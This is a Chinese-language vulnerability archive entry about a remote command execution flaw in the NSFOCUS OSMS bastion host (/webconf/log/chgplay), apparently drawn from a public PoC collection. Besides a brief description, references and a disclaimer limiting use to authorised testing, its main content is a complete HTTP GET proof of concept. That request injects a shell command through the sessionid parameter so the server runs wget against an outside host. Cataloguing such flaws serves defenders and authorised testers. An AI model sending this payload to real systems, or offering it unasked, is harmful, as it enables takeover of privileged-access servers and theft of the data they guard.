---
title: 绿盟 OSMS堡垒机 /webconf/log/chgplay 命令执行漏洞
cve: ''
severity: 严重
type: 命令执行,AI
vendor: 绿盟
product: 绿盟OSMS堡垒机
published: '2025-03-21'
poc: Public
language: http
source: https://gobysec.net/updates#NSFOCUS
biupoc_url: https://poc.biu.life/ti/GA018mw4eM_QFRY_H9GVNXlOXmS9gsikrb9CskFCSPBterY8IXnJFsQgZKz6mEdIJ56u8wTBoAAJ-Vs2vgH-49Vxq-wi1OobPO8pksgsAlGtbtK0d3j8
references:
- https://security.zone.ci/secarticles/wx/478692.html
- https://www.zhousa.com/archives/61235.html
- https://www.gm7.org/archives/22490
- https://www.ddpoc.com/DVB-2023-5366.html
- https://github.com/ibaiw/2023Hvv/blob/main/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20Exec%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E7%BB%BF%E7%9B%9F-SAS%E5%A0%A1%E5%9E%92%E6%9C%BA-Exec-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://bbs.decoyit.com/thread-591-1-1.html
- https://www.nsfocus.com.cn/html/2023/592_0811/72.html
---

# 绿盟 OSMS堡垒机 /webconf/log/chgplay 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GA018mw4eM_QFRY_H9GVNXlOXmS9gsikrb9CskFCSPBterY8IXnJFsQgZKz6mEdIJ56u8wTBoAAJ-Vs2vgH-49Vxq-wi1OobPO8pksgsAlGtbtK0d3j8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：命令执行,AI
- **影响产品**：绿盟OSMS堡垒机
- **收录日期**：2025-03-21
- **PoC 状态**：Public

## 描述

绿盟运维安全管理系统（OSMS）是一款以“零信任”为核心的运维安全管理系统，提供账号、认证、授权、审计等功能。该漏洞为远程命令执行（RCE）漏洞，攻击者可以通过构造恶意请求在目标服务器上执行任意命令，可能导致系统被完全攻陷、数据被窃取或未授权访问敏感信息。

## PoC

```http
GET /webconf/log/chgplay?cat=espc&sid=7473a85e535405e7bd991cb82b2f134c&status=charset&speed=10&sessionid=%3Bwget+http%3A%2F%2F10.11.12.24%3A8080%2FU1c2d98aa5ae03289.aF168a5a%3B HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br, zstd
Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7
Cache-Control: max-age=0
Connection: keep-alive
Cookie: sl-session=Un5KfxZfzGi33CofCdpZ+w==;
Sec-Ch-Ua: "Chromium";v="134", "NotA-Brand";v="24", "Google Chrome";v="134"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Windows"
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: none
Sec-Fetch-User: ?1
Upgrade-Insecure-Requests: 1
```

独立文件：[`pocs/2025/2025_绿盟-osms堡垒机-webconf-log-chgplay-命令执行漏洞.http`](../../pocs/2025/2025_绿盟-osms堡垒机-webconf-log-chgplay-命令执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#NSFOCUS
- https://security.zone.ci/secarticles/wx/478692.html
- https://www.zhousa.com/archives/61235.html
- https://www.gm7.org/archives/22490
- https://www.ddpoc.com/DVB-2023-5366.html
- https://github.com/ibaiw/2023Hvv/blob/main/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20Exec%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E7%BB%BF%E7%9B%9F-SAS%E5%A0%A1%E5%9E%92%E6%9C%BA-Exec-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://bbs.decoyit.com/thread-591-1-1.html
- https://www.nsfocus.com.cn/html/2023/592_0811/72.html
